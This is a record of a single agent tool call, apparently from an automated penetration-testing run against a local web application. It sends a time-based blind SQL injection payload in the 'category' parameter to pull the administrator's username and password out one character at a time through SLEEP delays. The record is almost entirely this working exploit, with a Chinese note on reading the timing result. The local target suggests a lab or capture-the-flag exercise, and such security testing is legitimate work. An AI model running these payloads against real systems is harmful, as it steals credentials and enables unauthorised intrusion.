# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第4字符ASCII=105(i), 否则需继续二分","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),4,1))=105,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"identifier":"sqli_time_blind_char4","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

